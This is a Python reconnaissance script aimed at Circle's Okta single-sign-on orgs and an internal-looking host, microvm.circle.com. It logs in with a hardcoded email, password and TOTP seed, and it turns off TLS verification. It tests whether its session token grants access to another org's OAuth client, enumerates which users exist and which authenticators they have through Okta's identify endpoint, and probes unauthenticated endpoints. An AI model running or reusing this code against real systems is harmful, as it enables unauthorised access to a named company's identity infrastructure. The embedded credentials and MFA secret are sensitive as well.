#!/usr/bin/env python3
# FINAL: is microvm's Okta org (circlefin.okta.com) reachable with any identity we can obtain?
# - compare org oids (circlefin vs login.circle.com)
# - microvm client exists at circlefin (200) but not at login.circle.com (invalid_client)
# - our login.circle.com sessionToken honored at circlefin? (authorize result)
# - OIE identify: user existence / available authenticators at circlefin
# - residual anon endpoints on microvm
import json, time, base64, hmac, hashlib, struct, socket, ssl, urllib.parse, re
from http.client import HTTPSConnection

UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
EMAIL = "alexchen356318@maildrop.cc"; PW = "Nq7-Tv2x-Lp9"
SECRET = "SBBTA7INCV3YYME7"; FID = "uftycjpm4p3n5caMT5d7"
CLIENT = "0oawpw7kl9CAPFXtK4x7"
REDIR = "https://microvm.circle.com/api/auth/callback/okta"
ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
ctx.set_alpn_protocols(["http/1.1"])
ipmap = {}
_real = socket.getaddrinfo
socket.getaddrinfo = lambda h, p, *a, **k: _real(ipmap.get(h, h), p, *a, **k)
jar = {}
def ckh(host): return "; ".join("%s=%s" % kv for kv in jar.get(host, {}).items())
def take(host, hs):
    for k, v in hs:
        if k.lower() != "set-cookie": continue
        f = v.split(";")[0]
        if "=" not in f: continue
        n, val = f.split("=", 1)
        if "max-age=0" in v.lower(): jar.setdefault(host, {}).pop(n.strip(), None)
        else: jar.setdefault(host, {})[n.strip()] = val.strip()
def http(host, method, path, body=None, ctype=None, extra=None, limit=120000, retries=2):
    last = ""
    for _ in range(retries):
        c = HTTPSConnection(host, 443, timeout=25, context=ctx)
        h = {"Host": host, "User-Agent": UA, "Accept": "*/*"}
        ck = ckh(host)
        if ck: h["Cookie"] = ck
        if ctype: h["Content-Type"] = ctype
        if extra: h.update(extra)
        try:
            c.request(method, path, body=body, headers=h)
            r = c.getresponse(); d = r.read(limit); hs = r.getheaders(); c.close(); take(host, hs)
            return r.status, {k.lower(): v for k, v in hs}, d
        except Exception as e:
            try: c.close()
            except Exception: pass
            last = "%s:%s" % (type(e).__name__, str(e)[:50]); time.sleep(1)
    return None, {"err": last}, b""
def g(t, st, hd, d, n=300):
    print("R %s | %s | ct=%s | loc=%s | err=%s | %s" % (
        t, st, hd.get("content-type", "")[:26], hd.get("location", "")[:170], hd.get("err", ""),
        re.sub(r"\s+", " ", d[:n].decode("utf-8", "replace"))), flush=True)
def totp(sec, off=0):
    k = base64.b32decode(sec.upper() + "=" * ((8 - len(sec) % 8) % 8))
    d = hmac.new(k, struct.pack(">Q", int(time.time()) // 30 + off), hashlib.sha1).digest()
    o = d[-1] & 0xf
    return "%06d" % ((struct.unpack(">I", d[o:o+4])[0] & 0x7fffffff) % 1000000)
def oid_of(tok):
    try:
        hdr = tok.split(".")[0]
        return json.loads(base64.urlsafe_b64decode(hdr + "=" * (-len(hdr) % 4))).get("oid")
    except Exception:
        return None

print("PUBIP", http("ifconfig.me", "GET", "/ip", limit=64)[2].decode().strip(), flush=True)
for h in ["login.circle.com", "circlefin.okta.com"]:
    ipmap[h] = h

# ---- 1. org identity ----
oids = {}
for org in ["login.circle.com", "circlefin.okta.com"]:
    st, hd, d = http(org, "GET", "/signin/default", extra={"Accept": "text/html"})
    hh = d.decode("utf-8", "replace")
    m = re.search(r"var modelDataBag = '(.+?)';", hh, re.S)
    tok = ""
    if m:
        s = m.group(1).encode().decode("unicode_escape")
        try: tok = json.loads(s).get("stateToken", "")
        except Exception: pass
    oids[org] = oid_of(tok)
    print("ORG %s status=%s oid=%s redirectByFormSubmit=%s" % (
        org, st, oids[org], "redirectByFormSubmit" in hh), flush=True)
    open("signin_%s.html" % org, "w").write(hh)
    # idp / social hints in the widget page
    hits = [k for k in ["Sign in with", "Microsoft", "Google", "idp-discovery", "appID", "registration"]
            if k.lower() in hh.lower()]
    print("  hints", hits, flush=True)

# ---- 2. microvm client at each org ----
q = {"response_type": "code", "client_id": CLIENT, "redirect_uri": REDIR, "scope": "openid profile email", "state": "s2"}
for org in ["circlefin.okta.com", "login.circle.com"]:
    st, hd, d = http(org, "GET", "/oauth2/v1/authorize?" + urllib.parse.urlencode(q), extra={"Accept": "text/html"})
    body = re.sub(r"\s+", " ", re.sub(r"<[^>]+>", " ", d.decode("utf-8", "replace")))[:200]
    errs = re.findall(r'"errorCode"\s*:\s*"([^"]+)"|error=([a-z_]+)', d.decode("utf-8", "replace")[:4000])
    print("AUTHZ client@%s -> %s loc=%s size=%d errs=%s body=%s" % (org, st, hd.get("location", "")[:120], len(d), errs[:3], body), flush=True)

# ---- 3. our Okta session; is it honored at circlefin? ----
st, hd, d = http("login.circle.com", "POST", "/api/v1/authn",
                 json.dumps({"username": EMAIL, "password": PW}).encode(), "application/json",
                 {"Accept": "application/json"})
j = json.loads(d); ST = j.get("sessionToken")
if not ST and j.get("status") == "MFA_REQUIRED":
    st, hd, d = http("login.circle.com", "POST", "/api/v1/authn/factors/%s/verify" % FID,
                     json.dumps({"stateToken": j["stateToken"], "passCode": totp(SECRET)}).encode(),
                     "application/json", {"Accept": "application/json"})
    ST = json.loads(d).get("sessionToken")
print("ST_circle", bool(ST), flush=True)
qq = dict(q); qq["sessionToken"] = ST
st, hd, d = http("circlefin.okta.com", "GET", "/oauth2/v1/authorize?" + urllib.parse.urlencode(qq), extra={"Accept": "text/html"})
print("AUTHZ with our ST @circlefin -> %s loc=%s size=%d" % (st, hd.get("location", "")[:200], len(d)), flush=True)
# authn in circlefin with our creds (expect E0000004 = not a member)
st, hd, d = http("circlefin.okta.com", "POST", "/api/v1/authn",
                 json.dumps({"username": EMAIL, "password": PW}).encode(), "application/json",
                 {"Accept": "application/json"})
g("AUTHN our creds @circlefin", st, hd, d, 200)

# ---- 4. OIE identify at circlefin: who exists? which authenticators? ----
st, hd, d = http("circlefin.okta.com", "GET", "/signin/default", extra={"Accept": "text/html"})
hh = d.decode("utf-8", "replace")
m = re.search(r"var modelDataBag = '(.+?)';", hh, re.S)
stateTok = ""
if m:
    s = m.group(1).encode().decode("unicode_escape")
    try: stateTok = json.loads(s).get("stateToken", "")
    except Exception: pass
for ident in [EMAIL, "noreply@circle.com", "zzz-not-a-user-951137@example.invalid"]:
    st, hd, d = http("circlefin.okta.com", "POST", "/idp/idx/introspect",
                     json.dumps({"stateToken": stateTok}).encode(), "application/json", {"Accept": "application/json"})
    try:
        sh = json.loads(d).get("stateHandle", "")
    except Exception:
        sh = ""
    if not sh:
        g("  introspect fail", st, hd, d, 200); continue
    st, hd, d = http("circlefin.okta.com", "POST", "/idp/idx/identify",
                     json.dumps({"stateHandle": sh, "identifier": ident}).encode(), "application/json",
                     {"Accept": "application/json"})
    txt = d.decode("utf-8", "replace")
    msgs = re.findall(r'"message"\s*:\s*"([^"]+)"', txt)
    rem = re.findall(r'"name"\s*:\s*"([a-z\-]+)"', txt)
    print("IDX identify %-45s -> %s rem=%s msg=%s" % (ident, st, sorted(set(rem))[:5], msgs[:2]), flush=True)

# ---- 5. anything else anonymous on microvm ----
ipmap["microvm.circle.com"] = "3.212.0.93"
for p in ["/healthz", "/api/health", "/health", "/version", "/api/v1/version", "/api/v1/"]:
    st, hd, d = http("microvm.circle.com", "GET", p, extra={"Accept": "application/json"})
    g("MV anon " + p, st, hd, d, 150)
print("DONE", flush=True)
